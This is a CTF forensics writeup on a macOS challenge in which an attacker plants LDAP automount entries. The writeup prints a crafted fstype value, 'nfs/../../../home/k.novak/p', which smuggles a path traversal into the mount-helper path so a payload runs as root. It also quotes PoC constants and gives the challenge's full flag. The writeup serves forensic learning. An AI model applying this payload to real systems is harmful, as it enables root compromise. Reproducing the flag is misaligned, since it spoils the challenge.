---
title: "NiteCTF 2026: Rosetta Forensics Writeup"
date: 2026-12-13
categories: 
  - "forensics"
  - "mac"
tags: 
  - "forensics"
  - "ctf"
  - "nitectf"
  - "e01"
  - "ldif"

---

This weekend I had a lot of fun solving some DFIR challenges in NiteCTF 2026. It has been a while since I posted some writeups, and guess who is back? I anticipate this will be the first writeup for NiteCTF and but won't be the last (hopefully).  

Alright, let's start with the challenge: Rosetta I. We are provided with:

1. LDIF files/logs? - Recordings of changes to LDAP directory, who mounted what etc. 
2. And a big 20GB E01 image of the affected MAC. 

And we need to find answers to these questions to make the flag:

* Account used to make the unauthorized changes
* Automount entry used for execution
* CVE exploited
* Timestamp of the malicious entries
* Path traversal payload

## LDIF Files

In LDIF files, we can find out who mounted what to LDAP, their usernames, timestamps etc. So considering the questions we need to answer and the big disk image, no questions asked we need to first check LDIF files to see what we can get out of them. Looking over entries in autohome ldif file, most entries are done by `admin`, however we can also see an unusual creator name: `m.ortiz`:

![Rosetta1](/assets/img/rosetta1.png)

So next obvious step is to check what `m.ortiz` actually mounted. She got two entries, and first one involves `k.novak`  automountKey:

![Rosetta2](/assets/img/rosetta2.png)

Next one looks more shadier. This time automountKey is `s.pierce` and we can see a path traversal kind of string there as well:

![Rosetta3](/assets/img/rosetta3.png)

Interesting findings, questions we need to answer involved path traversal payload, automount entry, timestamp, account and CVE. And surprisingly we can kind of see possible answers to these questions directly in LDIF files. Before we take a look at the actual answers, let's look at the CVE involving this attack.

## CVE

Finding the CVE is straightforward. We already know attack involves MAC, automount, path traversal. Quick google search reveals this repository: <https://github.com/redinpulse/CVE-2026-84568/> There is even a PoC there which involves certain strings we can use for grepping stuff:

```
TRAVERSAL_PREFIX = "nfs/../../../home/"  # runtime-validated 3-dot form
HELPER_PREFIX = "/sbin/mount_"
```

This CVE and the PoC provided looks quite like the answer we are looking for. So it is safe to say, CVE is definitely: `CVE-2026-84568`. Basic gist of the bug is that automount validation checks are passed through path traversal which leads to remote code execution. Quite a recent CVE, kudos to author finding such a recent CVE and making a CTF challenge out of it. 

## SOLUTION

Alright let's cut the dilly-dallying and discuss the answer now.

### Easy-Quick Way

Once I solved this challenge after spending hours understanding MAC disk images, where the logs are, what and how to extract etc. I came to realize, this challenge can be solved by one entry in ldif files, nothing else is really needed:

```
dn: automountKey=s.pierce,automountMapName=auto_home,dc=haldenbrook,dc=internal
automountKey: s.pierce
automountInformation: -fstype=nfs/../../../home/k.novak/p,rw,soft,intr 192.168.72.100:/tmp
objectClass: automount
structuralObjectClass: automount
entryUUID: 74d0d314-883b-1041-90ac-43593a326ae5
creatorsName: uid=m.ortiz,ou=People,dc=haldenbrook,dc=internal
createTimestamp: 20261127083000Z
entryCSN: 20261127083000.000000Z#000000#000#000000
modifiersName: uid=m.ortiz,ou=People,dc=haldenbrook,dc=internal
modifyTimestamp: 20261127083000Z
entryDN: automountKey=s.pierce,automountMapName=auto_home,dc=haldenbrook,dc=internal
```

This entry alone is enough to get answers. Let's go over them:

1. Account used to make the unauthorized changes:  `m.ortiz` . This one is obvious from LDIF entries, he has the weird and shady mounts.
2. Automount entry used for execution `s.pierce or k.novak` . Looking at the timestamps, k.novak came first, so it probably staged something through that p file.  For execution we are looking at `s.pierce` with that path traversal string there. At the worst case we can try both :)
3. This entry was created at `20261127083000Z`. Since this entry involves the path traversal, I think it is safe to assume we got the right target.
4. Already got the CVE with a google search: `CVE-2026-84568`
5. Path traversal payload is right there in fstype: `nfs/../../../home/k.novak/p`

And with this we get the flag : `nite{m.ortiz_s.pierce_CVE-2026-84568_20261127083000Z_nfs/../../../home/k.novak/p}` . How easy it was right? No need to deal with 20GB disk image, no need to figure out how to extract and decompress logs... 

Okay, but why fstype contains the payload here? This requires a bit more in depth understanding of the CVE.

### Understanding CVE

Since we are at it, let's see if I can understand the CVE a bit to summarize how the attack took place. I will probably make some mistakes, misdefine something etc., apologies in advance.

1. Auto mount mounts entries when something accesses /home/name by looking up entries in LDAP auto home map. Like if someone wants to access /home/yutas, it looks at automountKey yutas in the map, reads the mount options including fstype, and what to mount:

```
automountKey: s.pierce
automountInformation: -fstype=nfs/../../../home/k.novak/p,rw,soft,intr 192.168.72.100:/tmp

mount options: -fstype=nfs/../../../home/k.novak/p,rw,soft,intr
what to mount: 192.168.72.100:/tmp

So when s.pierce is accessed, it mounts 192.168.72.100:/tmp with the given mount options
```

2. `fstype` indicates what kind of filesystem it is. nfs is well nfs, and it uses helper: `/sbin/mount_nfs`. Interestingly, if what I understand this correctly, that helper is run as root. 

3. Traversal is used to escape the helper path `/sbin/mount_nfs`. With the payload we found it becomes:

```
/sbin/mount_nfs/../../../home/k.novak/p

becomes :

/home/k.novak/p
```

4. Remember that shady account `m.ortiz` had another automount entry:

```
automountKey: k.novak
automountInformation: -fstype=nfs,dev,rw,soft,intr 192.168.72.100:/export/c8x
```

And see that this time key is k.novak. Previous payload ends up accessing /home/k.novak/p which then triggers this entry to mount `192.168.72.100:/export/c8x` which ends up running `p` payload as root, nfs mount helper.

This is roughly the summary, I probably didn't do justice but still I wanted to investigate what really happened in this attack. In TL;DR: attacker writes two entries to LDAP, when `/home/s.pierce` is accessed, attack chain ends up running  `/home/k.novak/p as root` by using traversal to trick automountd to think this is a mount helper.  


### My way - PAIN

Now here comes to confession, it wasn't that easy for me, took me many hours. I was so close to submitting it easy way, but my flag didn't involve `nfs` prefix of the payload. I didn't understand the CVE, I didn't know how it worked so just used whatever reasonable as the payload part of the flag and it didn't work. Then I had to understand it, had to go inside that big chunky disk image. 

Well, I spent all the hours on this, so why not put some notes here, right? It was a bit of a rabbit hole, so I will just summarize it here:

1. Logs are kept in /private/var/db/diagnostics
2. Load the E01 image in FTK Imager, look at the DATA partition and navigate to log folder
3. See there are lots of files there and cry...
4. Find this tool:  <https://github.com/ydkhatri/mac_apt> to extract the unified logs from image as log archieve
5. Then realize extracted tools are compressed, you can't grep shit, cry again...
6. Find another tool to process those logs ...
7. And finally search for strings in logs to find this entry:

```
{
	"subsystem": null,
	"category": null,
	"thread_id": 58732,
	"pid": 1959,
	"euid": 0,
	"persona_id": null,
	"library": "/usr/libexec/automountd",
	"library_uuid": "1B00795420C63FA8997BAB3E0B0DEE00",
	"activity_id": 0,
	"parent_activity_id": null,
	"time": 1796834662858158800.0,
	"timestamp": "2026-12-09T16:44:22.858158848Z",
	"event_type": "Log",
	"log_type": "Default",
	"process": "/usr/libexec/automountd",
	"process_uuid": "1B00795420C63FA8997BAB3E0B0DEE00",
	"message": "Can't stat mount program /sbin/mount_nfs/../../../home/k.novak/p: No such file or directory",
	"format_string": "Can't stat mount program %s: %m",
	"boot_uuid": "71798B780A1945F19CDD2FAC3141DC29",
	"timezone_name": "Los_Angeles",
}
```
At this point, it clicked. I saw how nfs prefix was added to `/sbin/mount_` and how nfs is actually part of the payload. And then you realize, you spent all those hours just to see the same string from LDIF files and you start to cry ;-;.  

Jokes aside, it was a fun and informative challenge. I like going through rabbit holes, they always end up teaching me something new I didn't know before. I probably should have tried different combinations of payload before going through the big image and all those log extraction steps. But before this challenge, I submitted close to 100 rejected flags and was burned out of submitting wrong flags. That feeling suppressed my urges to submit and try different combinations. That challenge and how I got fixated on a bait is a story for another writeup. Sun is setting in the sky, yutas says bye byte... As always, keep learning!
  